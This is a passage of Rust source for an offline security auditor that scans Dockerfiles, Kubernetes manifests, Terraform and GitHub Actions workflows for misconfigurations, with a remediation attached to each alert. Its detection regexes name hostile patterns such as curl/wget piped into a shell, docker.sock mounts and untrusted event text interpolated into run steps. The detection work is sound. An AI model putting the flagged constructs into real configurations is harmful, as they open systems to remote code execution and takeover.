//! Pure-Rust, air-gapped Infrastructure-as-Code (IaC), container, CI/CD workflow,
//! and system infrastructure security auditor (32 high-signal rules, low false positives).

use crate::guard_deterministic::SecretRedactor;
use crate::models::{
    AlertSourceKind, BlindSpot, ComplianceTag, EvidenceSnippet, RedactionHitSummary,
    RemediationDiff, Severity, VerificationStatus, VerifiedAlert,
};
use ignore::WalkBuilder;
use jiff::Timestamp;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::fs;
use std::io;
use std::path::Path;
use thiserror::Error;

const MAX_IAC_FILE_BYTES: u64 = 4 * 1024 * 1024;
pub const IAC_RULE_COUNT: usize = 32;

#[derive(Debug, Error)]
pub enum IacAuditError {
    #[error("failed to access target path '{path}': {source}")]
    Io {
        path: String,
        #[source]
        source: io::Error,
    },
}

/// Aggregate result of a read-only, air-gapped IaC & infra configuration audit.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct IacAuditReport {
    pub target_path: String,
    pub files_scanned: usize,
    pub skipped_files: usize,
    pub alerts: Vec<VerifiedAlert>,
    pub rules_evaluated: usize,
    pub air_gapped: bool,
    pub read_only: bool,
    pub scanned_at: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub blind_spots: Vec<BlindSpot>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum IacFileKind {
    Dockerfile,
    KubernetesYaml,
    TerraformHcl,
    GitHubActions,
    NginxConf,
    PgHbaConf,
    SystemdService,
}

fn should_skip_dir(name: &str) -> bool {
    matches!(
        name,
        ".git"
            | "target"
            | "node_modules"
            | "dist"
            | "build"
            | ".venv"
            | "venv"
            | "__pycache__"
            | ".next"
            | ".nuxt"
            | ".turbo"
            | "vendor"
    )
}

fn is_test_dir(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    matches!(
        lower.as_str(),
        "tests" | "test" | "__tests__" | "fixtures" | "testdata" | "mocks" | "examples"
    )
}

fn classify_iac_file(rel_path: &str, content: &str) -> Option<IacFileKind> {
    let norm = rel_path.replace('\\', "/");
    let lower_path = norm.to_ascii_lowercase();
    let file_name = Path::new(&norm)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("");
    let lower_name = file_name.to_ascii_lowercase();

    if lower_name == "dockerfile"
        || lower_name.starts_with("dockerfile.")
        || lower_name.ends_with(".dockerfile")
    {
        return Some(IacFileKind::Dockerfile);
    }

    if lower_name.ends_with(".tf") || lower_name.ends_with(".tfvars") {
        return Some(IacFileKind::TerraformHcl);
    }

    if (lower_path.contains(".github/workflows/")
        || lower_path.starts_with(".github/workflows/"))
        && (lower_name.ends_with(".yml") || lower_name.ends_with(".yaml"))
    {
        return Some(IacFileKind::GitHubActions);
    }

    if lower_name == "pg_hba.conf" {
        return Some(IacFileKind::PgHbaConf);
    }

    if (lower_name.starts_with("nginx") && lower_name.ends_with(".conf"))
        || lower_name.ends_with(".nginx.conf")
    {
        return Some(IacFileKind::NginxConf);
    }

    if lower_name.ends_with(".service") {
        return Some(IacFileKind::SystemdService);
    }

    if lower_name.ends_with(".yml") || lower_name.ends_with(".yaml") {
        let has_api_version = content
            .lines()
            .any(|l| l.trim_start().starts_with("apiVersion:"));
        let has_kind = content
            .lines()
            .any(|l| l.trim_start().starts_with("kind:"));
        if has_api_version && has_kind {
            return Some(IacFileKind::KubernetesYaml);
        }
    }

    None
}

#[allow(clippy::too_many_arguments)]
fn make_iac_alert(
    rule_id: &str,
    seq: usize,
    title: &str,
    severity: Severity,
    cwe_id: &str,
    mitre: Option<&str>,
    file_path: &str,
    line_no: usize,
    raw_line: &str,
    why_it_matters: &str,
    remediation_title: &str,
    replacement: &str,
    redactor: &SecretRedactor,
    include_redaction_hits: bool,
) -> VerifiedAlert {
    let (safe_line, hits) = redactor.redact(raw_line);
    let redaction_hits = if include_redaction_hits {
        hits.into_iter()
            .map(|h| RedactionHitSummary {
                pattern_name: h.pattern_name,
                count: 1,
                masked_preview: h.masked_preview,
            })
            .collect()
    } else {
        Vec::new()
    };

    VerifiedAlert {
        id: format!("{rule_id}-{seq:04}"),
        title: title.to_string(),
        severity,
        cwe_id: cwe_id.to_string(),
        cve_id: None,
        mitre_attack: mitre.map(|s| s.to_string()),
        compliance_tags: vec![ComplianceTag::Tt09Nhnn, ComplianceTag::Nd13D23],
        evidence: EvidenceSnippet {
            file_path: file_path.to_string(),
            line_start: line_no,
            line_end: line_no,
            code_lines: vec![safe_line.clone()],
            verified: true,
            verification_note: Some("Verified against IaC configuration line on disk".to_string()),
        },
        why_it_matters: why_it_matters.to_string(),
        remediation: RemediationDiff {
            title: remediation_title.to_string(),
            removed_lines: vec![safe_line.clone()],
            added_lines: vec![replacement.to_string()],
            unified_diff: format!("- {}\n+ {}", safe_line, replacement),
        },
        verification_status: VerificationStatus::Verified,
        false_positive: false,
        source_kind: AlertSourceKind::IacConfig,
        exact_quote: Some(safe_line),
        redaction_hits,
        suggested_containment_cmd: None,
        package_name: None,
        package_version: None,
        fixed_in: None,
        evidence_source: Some(format!("iac:{rule_id}")),
        is_cisa_kev: false,
        kev_ransomware: false,
        crown_jewel: false,
    }
}

fn scan_dockerfile(rel_path: &str, content: &str, redactor: &SecretRedactor) -> Vec<VerifiedAlert> {
    let from_re =
        Regex::new(r"(?i)^\s*FROM\s+(?:--platform=\S+\s+)?([^\s]+)(?:\s+AS\s+([A-Za-z0-9_.-]+))?")
            .expect("valid FROM regex");
    let user_re = Regex::new(r"(?i)^\s*USER\s+([^\s#]+)").expect("valid USER regex");
    let pipe_sh_re =
        Regex::new(r"(?i)\b(?:curl|wget)\b[^|\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b")
            .expect("valid pipe sh regex");
    let add_http_re = Regex::new(r"(?i)^\s*ADD\s+http://").expect("valid ADD http regex");
    let expose_re = Regex::new(r"(?i)^\s*EXPOSE\s+(.+)").expect("valid EXPOSE regex");
    let env_secret_re = Regex::new(
        r#"(?i)^\s*(?:ENV|ARG)\s+([A-Z0-9_]*(?:PASSWORD|PASSWD|SECRET|API_KEY|TOKEN|PRIVATE_KEY|ACCESS_KEY)[A-Z0-9_]*)\s*[=\s]\s*["']?([^\s"'$#]+)["']?"#,
    )
    .expect("valid ENV secret regex");
    let chmod777_re = Regex::new(r"(?i)\bchmod\s+(?:-[A-Za-z]+\s+)*0?777\b")
        .expect("valid chmod 777 regex");

    let mut alerts = Vec::new();
    let mut defined_stages: HashSet<String> = HashSet::new();
    let mut last_from_line: Option<(usize, String)> = None;
    let mut final_stage_user: Option<(usize, String, String)> = None;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        if let Some(caps) = from_re.captures(raw_line) {
            let image = caps[1].trim();
            last_from_line = Some((line_no, raw_line.to_string()));
            final_stage_user = None;

            let lower_img = image.to_ascii_lowercase();
            let is_stage_ref = defined_stages.contains(&lower_img);
            let is_arg_var = image.contains('$');
            if lower_img != "scratch" && !is_stage_ref && !is_arg_var {
                let has_digest = image.contains("@sha256:");
                let has_tag = image
                    .rsplit('/')
                    .next()
                    .map(|tail| tail.contains(':'))
                    .unwrap_or(false);
                if !has_digest && (!has_tag || lower_img.ends_with(":latest")) {
                    alerts.push(make_iac_alert(
                        "VAEGIS-IAC-DOCKER-002",
                        alerts.len() + 1,
                        "Dockerfile uses unpinned or :latest base image",
                        Severity::Medium,
                        "CWE-1104",
                        Some("T1195.002"),
                        rel_path,
                        line_no,
                        raw_line,
                        "Using ':latest' or untagged base images breaks reproducible builds and exposes containers to supply-chain drift.",
                        "Pin base image to an explicit version tag and SHA-256 digest",
                        "FROM <image>:<version>@sha256:<pinned_digest>",
                        redactor,
                        false,
                    ));
                }
            }

            if let Some(alias) = caps.get(2) {
                defined_stages.insert(alias.as_str().to_ascii_lowercase());
            }
            continue;
        }

        if let Some(caps) = user_re.captures(raw_line) {
            let user_spec = caps[1].trim().to_string();
            final_stage_user = Some((line_no, raw_line.to_string(), user_spec));
            continue;
        }

        if pipe_sh_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-DOCKER-003",
                alerts.len() + 1,
                "Dockerfile pipes remote curl/wget script directly into shell",
                Severity::High,
                "CWE-494",
                Some("T1059.004"),
                rel_path,
                line_no,
                raw_line,
                "Piping remote scripts directly into sh/bash executes unverified code without checksum validation.",
                "Download script, verify SHA-256 checksum, then execute",
                "RUN curl -fsSL https://example.com/install.sh -o /tmp/install.sh && echo '<sha256>  /tmp/install.sh' | sha256sum -c - && sh /tmp/install.sh",
                redactor,
                false,
            ));
        }

        if add_http_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-DOCKER-004",
                alerts.len() + 1,
                "Dockerfile uses insecure ADD over plaintext HTTP",
                Severity::High,
                "CWE-319",
                Some("T1557"),
                rel_path,
                line_no,
                raw_line,
                "ADD with an http:// URL fetches artifacts over cleartext without TLS integrity or signature verification.",
                "Use HTTPS with explicit checksum verification or local COPY",
                "COPY ./verified-artifact.tar.gz /app/",
                redactor,
                false,
            ));
        }

        if let Some(caps) = expose_re.captures(raw_line) {
            let ports_str = &caps[1];
            let sensitive = ["22", "2375", "5432", "6379", "3306", "27017"];
            let exposed_bad: Vec<&str> = ports_str
                .split_whitespace()
                .map(|tok| tok.split('/').next().unwrap_or(tok))
                .filter(|p| sensitive.contains(p))
                .collect();
            if !exposed_bad.is_empty() {
                alerts.push(make_iac_alert(
                    "VAEGIS-IAC-DOCKER-005",
                    alerts.len() + 1,
                    &format!(
                        "Dockerfile exposes sensitive administration/database port ({})",
                        exposed_bad.join(", ")
                    ),
                    Severity::Medium,
                    "CWE-200",
                    Some("T1046"),
                    rel_path,
                    line_no,
                    raw_line,
                    "Exposing SSH, Docker daemon, or database ports from container images widens network attack surface.",
                    "Remove sensitive EXPOSE directive and bind internal services over private networks",
                    "# Removed sensitive EXPOSE port",
                    redactor,
                    false,
                ));
            }
        }

        let (_, secret_hits) = redactor.redact(raw_line);
        let env_secret_match = env_secret_re.captures(raw_line).and_then(|c| {
            let val = c[2].trim();
            let lower = val.to_ascii_lowercase();
            if val.len() >= 6
                && !lower.contains("example")
                && !lower.contains("changeme")
                && !lower.contains("placeholder")
                && !lower.starts_with('<')
                && !lower.starts_with("${")
            {
                Some(c[1].to_string())
            } else {
                None
            }
        });
        if (!secret_hits.is_empty() && (trimmed.to_ascii_uppercase().starts_with("ENV ") || trimmed.to_ascii_uppercase().starts_with("ARG ")))
            || env_secret_match.is_some()
        {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-DOCKER-006",
                alerts.len() + 1,
                "Hardcoded secret in Dockerfile ENV/ARG layer",
                Severity::Critical,
                "CWE-798",
                Some("T1552.001"),
                rel_path,
                line_no,
                raw_line,
                "Secrets baked into Dockerfile ENV/ARG persist permanently in image layers and docker history.",
                "Inject secrets at runtime via BuildKit --mount=type=secret or orchestrator secrets",
                "RUN --mount=type=secret,id=app_secret ...",
                redactor,
                true,
            ));
        }

        if chmod777_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-DOCKER-007",
                alerts.len() + 1,
                "Dockerfile sets world-writable permissions (chmod 777)",
                Severity::Medium,
                "CWE-732",
                Some("T1222.002"),
                rel_path,
                line_no,
                raw_line,
                "World-writable files/directories inside containers allow unprivileged processes to tamper with executables or configs.",
                "Apply least-privilege permissions (e.g. chmod 750 or 640)",
                "RUN chmod 750 /app",
                redactor,
                false,
            ));
        }
    }

    // Final stage USER check (VAEGIS-IAC-DOCKER-001)
    if let Some((from_line_no, from_raw)) = last_from_line {
        match final_stage_user {
            None => {
                alerts.push(make_iac_alert(
                    "VAEGIS-IAC-DOCKER-001",
                    alerts.len() + 1,
                    "Dockerfile missing non-root USER instruction in final stage",
                    Severity::High,
                    "CWE-250",
                    Some("T1611"),
                    rel_path,
                    from_line_no,
                    &from_raw,
                    "Containers without an explicit non-root USER default to UID 0 (root), increasing container breakout blast radius.",
                    "Add a dedicated non-root USER in the final build stage",
                    "USER 10001:10001",
                    redactor,
                    false,
                ));
            }
            Some((u_line, u_raw, u_spec)) => {
                let uid_part = u_spec.split(':').next().unwrap_or(&u_spec);
                if uid_part.eq_ignore_ascii_case("root") || uid_part == "0" {
                    alerts.push(make_iac_alert(
                        "VAEGIS-IAC-DOCKER-001",
                        alerts.len() + 1,
                        "Dockerfile runs final stage as root (USER root / 0)",
                        Severity::High,
                        "CWE-250",
                        Some("T1611"),
                        rel_path,
                        u_line,
                        &u_raw,
                        "Running container processes as root violates least privilege and facilitates host privilege escalation.",
                        "Switch to a non-root UID before CMD/ENTRYPOINT",
                        "USER 10001:10001",
                        redactor,
                        false,
                    ));
                }
            }
        }
    }

    alerts
}

fn scan_kubernetes_yaml(
    rel_path: &str,
    content: &str,
    redactor: &SecretRedactor,
) -> Vec<VerifiedAlert> {
    let privileged_re = Regex::new(r"^\s*privileged\s*:\s*true\b").expect("valid k8s regex");
    let host_net_re = Regex::new(r"^\s*hostNetwork\s*:\s*true\b").expect("valid k8s regex");
    let host_pid_ipc_re =
        Regex::new(r"^\s*(?:hostPID|hostIPC)\s*:\s*true\b").expect("valid k8s regex");
    let run_as_root_re =
        Regex::new(r"^\s*(?:runAsUser\s*:\s*0\b|runAsNonRoot\s*:\s*false\b)").expect("valid regex");
    let priv_esc_re =
        Regex::new(r"^\s*allowPrivilegeEscalation\s*:\s*true\b").expect("valid regex");
    let ro_fs_false_re =
        Regex::new(r"^\s*readOnlyRootFilesystem\s*:\s*false\b").expect("valid regex");
    let docker_sock_re = Regex::new(r"docker\.sock").expect("valid docker sock regex");
    let dangerous_cap_re =
        Regex::new(r"(?i)\b(?:ALL|SYS_ADMIN|NET_ADMIN|SYS_PTRACE|NET_RAW)\b").expect("cap regex");
    let sensitive_hostpath_re =
        Regex::new(r#"^\s*path\s*:\s*["']?(?:/|/etc|/proc|/sys|/root|/var/run)["']?\s*(?:#.*)?$"#)
            .expect("hostPath regex");

    let mut alerts = Vec::new();
    let mut in_cap_add = false;
    let mut cap_add_indent = 0usize;
    let mut in_host_path = false;
    let mut host_path_indent = 0usize;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let indent = raw_line.len() - raw_line.trim_start_matches(' ').len();

        if in_cap_add && indent <= cap_add_indent && !trimmed.starts_with('-') {
            in_cap_add = false;
        }
        if in_host_path && indent <= host_path_indent {
            in_host_path = false;
        }

        if privileged_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-001",
                alerts.len() + 1,
                "Kubernetes container runs in privileged mode",
                Severity::Critical,
                "CWE-250",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "Privileged containers disable Linux namespace/seccomp isolation and allow trivial host node takeover.",
                "Disable privileged mode in securityContext",
                "          privileged: false",
                redactor,
                false,
            ));
        }

        if host_net_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-002",
                alerts.len() + 1,
                "Kubernetes Pod enables hostNetwork: true",
                Severity::High,
                "CWE-668",
                Some("T1610"),
                rel_path,
                line_no,
                raw_line,
                "Sharing the host network namespace lets the pod sniff host traffic and reach loopback-only node services.",
                "Disable hostNetwork unless strictly required for CNI daemons",
                "      hostNetwork: false",
                redactor,
                false,
            ));
        }

        if host_pid_ipc_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-003",
                alerts.len() + 1,
                "Kubernetes Pod shares host PID or IPC namespace",
                Severity::High,
                "CWE-668",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "hostPID/hostIPC exposes host process memory, /proc secrets, and shared IPC segments to the container.",
                "Disable hostPID and hostIPC",
                "      hostPID: false",
                redactor,
                false,
            ));
        }

        if run_as_root_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-004",
                alerts.len() + 1,
                "Kubernetes securityContext allows root execution (runAsUser: 0 / runAsNonRoot: false)",
                Severity::High,
                "CWE-250",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "Running Kubernetes workloads as UID 0 increases impact of RCE or volume misconfigurations.",
                "Enforce runAsNonRoot: true and non-zero runAsUser",
                "          runAsNonRoot: true\n          runAsUser: 10001",
                redactor,
                false,
            ));
        }

        if priv_esc_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-005",
                alerts.len() + 1,
                "Kubernetes container permits allowPrivilegeEscalation: true",
                Severity::High,
                "CWE-269",
                Some("T1548"),
                rel_path,
                line_no,
                raw_line,
                "allowPrivilegeEscalation: true permits setuid binaries and capability elevation inside the container.",
                "Set allowPrivilegeEscalation: false",
                "          allowPrivilegeEscalation: false",
                redactor,
                false,
            ));
        }

        if ro_fs_false_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-006",
                alerts.len() + 1,
                "Kubernetes container disables readOnlyRootFilesystem",
                Severity::Medium,
                "CWE-732",
                Some("T1609"),
                rel_path,
                line_no,
                raw_line,
                "A writable root filesystem allows attackers to drop payloads or modify application binaries post-exploit.",
                "Enable readOnlyRootFilesystem: true and mount emptyDir for /tmp",
                "          readOnlyRootFilesystem: true",
                redactor,
                false,
            ));
        }

        if docker_sock_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-007",
                alerts.len() + 1,
                "Kubernetes Pod mounts host Docker socket (docker.sock)",
                Severity::Critical,
                "CWE-250",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "Mounting docker.sock grants unrestricted root-equivalent control over the host node.",
                "Remove docker.sock hostPath mount and use rootless build tools (Kaniko/BuildKit)",
                "# Remove hostPath mount to /var/run/docker.sock",
                redactor,
                false,
            ));
        }

        if trimmed.starts_with("hostPath:") {
            in_host_path = true;
            host_path_indent = indent;
        } else if in_host_path && sensitive_hostpath_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-009",
                alerts.len() + 1,
                "Kubernetes Pod mounts sensitive host filesystem path via hostPath",
                Severity::High,
                "CWE-552",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "Mounting host root or system directories (/etc, /proc, /sys, /root) breaks container isolation.",
                "Replace sensitive hostPath with emptyDir or scoped PersistentVolumeClaim",
                "        emptyDir: {}",
                redactor,
                false,
            ));
        }

        if trimmed.starts_with("add:") {
            if dangerous_cap_re.is_match(trimmed) {
                alerts.push(make_iac_alert(
                    "VAEGIS-IAC-K8S-008",
                    alerts.len() + 1,
                    "Kubernetes container grants dangerous Linux capabilities",
                    Severity::High,
                    "CWE-250",
                    Some("T1611"),
                    rel_path,
                    line_no,
                    raw_line,
                    "Adding ALL, SYS_ADMIN, NET_ADMIN, or SYS_PTRACE capabilities enables container escape and host snooping.",
                    "Drop ALL capabilities and omit dangerous additions",
                    "            drop: [\"ALL\"]",
                    redactor,
                    false,
                ));
            } else {
                in_cap_add = true;
                cap_add_indent = indent;
            }
        } else if in_cap_add && trimmed.starts_with('-') && dangerous_cap_re.is_match(trimmed) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-K8S-008",
                alerts.len() + 1,
                "Kubernetes container grants dangerous Linux capability in capabilities.add",
                Severity::High,
                "CWE-250",
                Some("T1611"),
                rel_path,
                line_no,
                raw_line,
                "Granting ALL, SYS_ADMIN, NET_ADMIN, or SYS_PTRACE enables host takeover from inside the pod.",
                "Remove dangerous capability and drop ALL capabilities",
                "            drop: [\"ALL\"]",
                redactor,
                false,
            ));
        }
    }

    alerts
}

fn scan_terraform_hcl(
    rel_path: &str,
    content: &str,
    redactor: &SecretRedactor,
) -> Vec<VerifiedAlert> {
    let s3_public_acl_re =
        Regex::new(r#"(?i)\bacl\s*=\s*"(?:public-read|public-read-write|authenticated-read)""#)
            .expect("valid s3 acl regex");
    let block_public_false_re = Regex::new(
        r"(?i)\b(?:block_public_acls|block_public_policy|ignore_public_acls|restrict_public_buckets)\s*=\s*false\b",
    )
    .expect("valid block_public regex");
    let publicly_accessible_re =
        Regex::new(r"(?i)\bpublicly_accessible\s*=\s*true\b").expect("valid rds public regex");
    let storage_unencrypted_re =
        Regex::new(r"(?i)\b(?:storage_encrypted|encrypted)\s*=\s*false\b")
            .expect("valid encrypted regex");
    let iam_wildcard_re = Regex::new(
        r#"(?i)(?:"(?:Action|Resource)"\s*:\s*(?:"\*"|\[\s*"\*"\s*\])|\b(?:actions|resources)\s*=\s*\[\s*"\*"\s*\])"#,
    )
    .expect("valid iam wildcard regex");
    let imds_v1_re =
        Regex::new(r#"(?i)\bhttp_tokens\s*=\s*"optional""#).expect("valid imds regex");
    let port_num_re = Regex::new(r"(?i)\b(?:from_port|to_port)\s*=\s*(\d+)").expect("port regex");
    let open_cidr_re = Regex::new(r#"0\.0\.0\.0/0|::/0"#).expect("cidr regex");

    let mut alerts = Vec::new();
    let lines: Vec<&str> = content.lines().collect();

    // Line-level Terraform rules
    for (idx, raw_line) in lines.iter().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with("//") {
            continue;
        }

        if s3_public_acl_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-002",
                alerts.len() + 1,
                "Terraform S3 bucket grants public ACL",
                Severity::Critical,
                "CWE-732",
                Some("T1530"),
                rel_path,
                line_no,
                raw_line,
                "Public S3 ACLs expose objects to unauthenticated internet read or write access.",
                "Set S3 bucket ACL to private",
                "  acl = \"private\"",
                redactor,
                false,
            ));
        }

        if block_public_false_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-003",
                alerts.len() + 1,
                "Terraform disables S3 Public Access Block guard",
                Severity::High,
                "CWE-732",
                Some("T1530"),
                rel_path,
                line_no,
                raw_line,
                "Disabling block_public_acls/block_public_policy removes account/bucket guardrails against accidental public exposure.",
                "Enable all S3 Public Access Block flags",
                "  block_public_acls = true",
                redactor,
                false,
            ));
        }

        if publicly_accessible_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-004",
                alerts.len() + 1,
                "Terraform database/RDS resource sets publicly_accessible = true",
                Severity::High,
                "CWE-284",
                Some("T1190"),
                rel_path,
                line_no,
                raw_line,
                "Exposing relational databases directly to the public internet invites brute-force and exploit attacks.",
                "Keep database instances inside private subnets",
                "  publicly_accessible = false",
                redactor,
                false,
            ));
        }

        if storage_unencrypted_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-005",
                alerts.len() + 1,
                "Terraform resource disables storage encryption at rest",
                Severity::High,
                "CWE-311",
                Some("T1530"),
                rel_path,
                line_no,
                raw_line,
                "Unencrypted RDS/EBS storage violates ND13/TT09 data-at-rest protection mandates.",
                "Enable KMS encryption at rest",
                "  storage_encrypted = true",
                redactor,
                false,
            ));
        }

        if iam_wildcard_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-006",
                alerts.len() + 1,
                "Terraform IAM policy grants wildcard ('*') action or resource",
                Severity::Critical,
                "CWE-732",
                Some("T1098"),
                rel_path,
                line_no,
                raw_line,
                "Wildcard IAM Action/Resource grants excessive administrative privileges across cloud resources.",
                "Scope IAM actions and ARNs to least-privilege resources",
                "  actions = [\"s3:GetObject\"]",
                redactor,
                false,
            ));
        }

        if imds_v1_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-TF-007",
                alerts.len() + 1,
                "Terraform EC2 metadata_options allows IMDSv1 (http_tokens = \"optional\")",
                Severity::High,
                "CWE-918",
                Some("T1552.005"),
                rel_path,
                line_no,
                raw_line,
                "IMDSv1 enables SSRF-based credential theft from the EC2 instance metadata service.",
                "Enforce IMDSv2 with http_tokens = \"required\"",
                "    http_tokens = \"required\"",
                redactor,
                false,
            ));
        }
    }

    // Block-level Terraform ingress check (VAEGIS-IAC-TF-001): 0.0.0.0/0 on sensitive ports
    let sensitive_ports: [u16; 6] = [22, 3389, 5432, 3306, 6379, 27017];
    let mut idx = 0usize;
    while idx < lines.len() {
        let trimmed = lines[idx].trim();
        let is_ingress_block = trimmed.starts_with("ingress") && trimmed.contains('{')
            || (trimmed.contains("aws_security_group_rule") && trimmed.contains('{'));
        if !is_ingress_block {
            idx += 1;
            continue;
        }

        let start_idx = idx;
        let mut depth: i32 = 0;
        let mut from_port: Option<u16> = None;
        let mut to_port: Option<u16> = None;
        let mut is_egress = false;
        let mut open_cidr_line: Option<(usize, &str)> = None;

        while idx < lines.len() {
            let line = lines[idx];
            depth += line.chars().filter(|&c| c == '{').count() as i32;
            depth -= line.chars().filter(|&c| c == '}').count() as i32;

            let lower = line.to_ascii_lowercase();
            if lower.contains("type") && lower.contains("\"egress\"") {
                is_egress = true;
            }
            if let Some(caps) = port_num_re.captures(line) {
                if let Ok(port) = caps[1].parse::<u16>() {
                    if lower.contains("from_port") {
                        from_port = Some(port);
                    } else if lower.contains("to_port") {
                        to_port = Some(port);
                    }
                }
            }
            if open_cidr_re.is_match(line) && open_cidr_line.is_none() {
                open_cidr_line = Some((idx + 1, line));
            }

            idx += 1;
            if depth <= 0 && idx > start_idx {
                break;
            }
        }

        if !is_egress {
            if let Some((cidr_line_no, cidr_raw)) = open_cidr_line {
                let fp = from_port.unwrap_or(0);
                let tp = to_port.unwrap_or(fp);
                let hits_sensitive = sensitive_ports
                    .iter()
                    .any(|&p| (fp <= p && p <= tp) || (fp == 0 && tp == 0));
                if hits_sensitive {
                    alerts.push(make_iac_alert(
                        "VAEGIS-IAC-TF-001",
                        alerts.len() + 1,
                        "Terraform security group allows 0.0.0.0/0 ingress on sensitive port",
                        Severity::Critical,
                        "CWE-284",
                        Some("T1190"),
                        rel_path,
                        cidr_line_no,
                        cidr_raw,
                        "Allowing 0.0.0.0/0 or ::/0 ingress to SSH/RDP/DB ports exposes critical infrastructure directly to the internet.",
                        "Restrict cidr_blocks to corporate VPN/bastion CIDR ranges",
                        "    cidr_blocks = [\"10.0.0.0/8\"]",
                        redactor,
                        false,
                    ));
                }
            }
        }
    }

    alerts
}

fn scan_github_actions(
    rel_path: &str,
    content: &str,
    redactor: &SecretRedactor,
) -> Vec<VerifiedAlert> {
    let uses_re = Regex::new(r#"^\s*(?:-\s+)?uses\s*:\s*["']?([^\s"'#]+)["']?"#)
        .expect("valid GHA uses regex");
    let sha_pin_re = Regex::new(r"@[0-9a-fA-F]{40}$").expect("valid 40-char sha regex");
    let write_all_re = Regex::new(r"^\s*permissions\s*:\s*write-all\b").expect("valid perm regex");
    let pr_target_re = Regex::new(r"^\s*(?:-\s+)?pull_request_target\b").expect("pr_target regex");
    let head_checkout_re = Regex::new(
        r"ref\s*:\s*\$\{\{\s*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref)\s*\}\}",
    )
    .expect("head checkout regex");
    let untrusted_expr_re = Regex::new(
        r"\$\{\{\s*(?:github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.(?:ref|label))|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|head_commit\.message|commits\[\d+\]\.message)|github\.head_ref)\s*\}\}",
    )
    .expect("untrusted expr regex");

    let mut alerts = Vec::new();
    let mut has_pr_target = false;
    let mut block_scalar_indent: Option<usize> = None;
    let mut in_run_block = false;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        let indent = raw_line.len() - raw_line.trim_start_matches(' ').len();

        // Maintain YAML block scalar state (`key: |`, `key: >`, `key: |-`, `key: >-`)
        if let Some(base_indent) = block_scalar_indent {
            if !trimmed.is_empty() && indent <= base_indent {
                block_scalar_indent = None;
                in_run_block = false;
            }
        }

        if let Some(_base) = block_scalar_indent {
            // Inside a block scalar: ONLY check untrusted interpolation if this block belongs to `run:`!
            if in_run_block && untrusted_expr_re.is_match(raw_line) {
                alerts.push(make_iac_alert(
                    "VAEGIS-IAC-GHA-004",
                    alerts.len() + 1,
                    "GitHub Actions script injection via untrusted ${{ github.event.* }} in run:",
                    Severity::Critical,
                    "CWE-78",
                    Some("T1059.004"),
                    rel_path,
                    line_no,
                    raw_line,
                    "Interpolating attacker-controlled PR/issue/comment text directly inside run: allows arbitrary shell command injection.",
                    "Pass untrusted values through step env: and reference \"$ENV_VAR\" in shell",
                    "        env:\n          UNTRUSTED_INPUT: ${{ github.event.issue.title }}\n        run: printf '%s\\n' \"$UNTRUSTED_INPUT\"",
                    redactor,
                    false,
                ));
            }
            continue;
        }

        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }

        // Detect start of any YAML block scalar (`|` or `>` at end of mapping line)
        let is_run_key = trimmed.starts_with("run:") || trimmed.starts_with("- run:");
        if let Some((_, val_part)) = trimmed.split_once(':') {
            let val_clean = val_part.split('#').next().unwrap_or(val_part).trim();
            if matches!(val_clean, "|" | "|-" | "|+" | ">" | ">-" | ">+") {
                block_scalar_indent = Some(indent);
                in_run_block = is_run_key;
                continue;
            }
        }

        // Single-line `run: ...` untrusted interpolation check
        if is_run_key && untrusted_expr_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-GHA-004",
                alerts.len() + 1,
                "GitHub Actions script injection via untrusted ${{ github.event.* }} in run:",
                Severity::Critical,
                "CWE-78",
                Some("T1059.004"),
                rel_path,
                line_no,
                raw_line,
